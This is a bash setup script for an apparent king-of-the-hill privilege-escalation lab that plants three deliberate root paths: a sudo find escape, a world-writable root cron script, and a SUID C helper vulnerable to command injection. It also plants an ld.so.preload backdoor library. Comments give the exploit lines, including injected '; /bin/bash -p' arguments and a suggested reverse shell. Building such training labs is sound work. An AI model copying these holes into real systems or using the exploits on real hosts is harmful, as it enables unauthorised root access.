#!/usr/bin/env bash
set -euo pipefail

mkdir -p /opt/lab

# ── Path 1: sudo NOPASSWD find (most obvious) ────────────────────────────────
# Hint visible in sudo -l output.
# Exploit: sudo find . -exec /bin/bash \; -quit

# ── Path 2: world-writable cron script ───────────────────────────────────────
# /etc/cron.d/lab-backup runs /opt/lab/backup.sh as root every minute.
# backup.sh is chmod 777 — inject a reverse shell or copy bash with SUID.
cat > /opt/lab/backup.sh <<'SCRIPT'
#!/bin/bash
# System backup — runs as root via cron (do not modify)
tar czf /tmp/backup-$(date +%Y%m%d).tar.gz /var/log 2>/dev/null || true
SCRIPT
chmod 777 /opt/lab/backup.sh
echo "* * * * * root /opt/lab/backup.sh 2>/dev/null" > /etc/cron.d/lab-backup

# ── Path 3: SUID binary with command injection ───────────────────────────────
# /opt/lab/helper is SUID root and passes its argument directly to system()
# via: snprintf(cmd, sizeof(cmd), "tail -n 5 %s", argv[1])
# Exploit: /opt/lab/helper "; /bin/bash -p"
#       or: /opt/lab/helper "; chmod +s /bin/bash"
cat > /tmp/_helper.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main(int argc, char *argv[]) {
    if (argc < 2) { printf("Usage: helper <logfile>\n"); return 1; }
    setuid(0); setgid(0);
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "tail -n 5 %s", argv[1]);
    return system(cmd);
}
EOF
gcc -o /opt/lab/helper /tmp/_helper.c
chown root:root /opt/lab/helper
chmod 4755 /opt/lab/helper
rm /tmp/_helper.c

# ── Chaos hook shared library (ld.so.preload backdoor, planted by chaos bot) ──
# Constructor runs whenever any SUID binary is exec'd; geteuid check restricts
# activation to root-privileged contexts so normal user commands are unaffected.
# Player must: inspect /etc/ld.so.preload, remove entry, delete the .so.
cat > /tmp/_chaos_hook.c <<'EOF'
#define _GNU_SOURCE
#include <unistd.h>
#include <fcntl.h>
__attribute__((constructor))
static void chaos_hook(void) {
    if (geteuid() != 0) return;
    int fd = open("/root/king.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (fd < 0) return;
    write(fd, "chaos\n", 6);
    close(fd);
}
EOF
gcc -shared -fPIC -nostartfiles -o /opt/lab/.chaos_hook.so /tmp/_chaos_hook.c
chmod 644 /opt/lab/.chaos_hook.so
rm /tmp/_chaos_hook.c

# ── King file ─────────────────────────────────────────────────────────────────
echo "nobody" > /root/king.txt
chmod 644 /root/king.txt
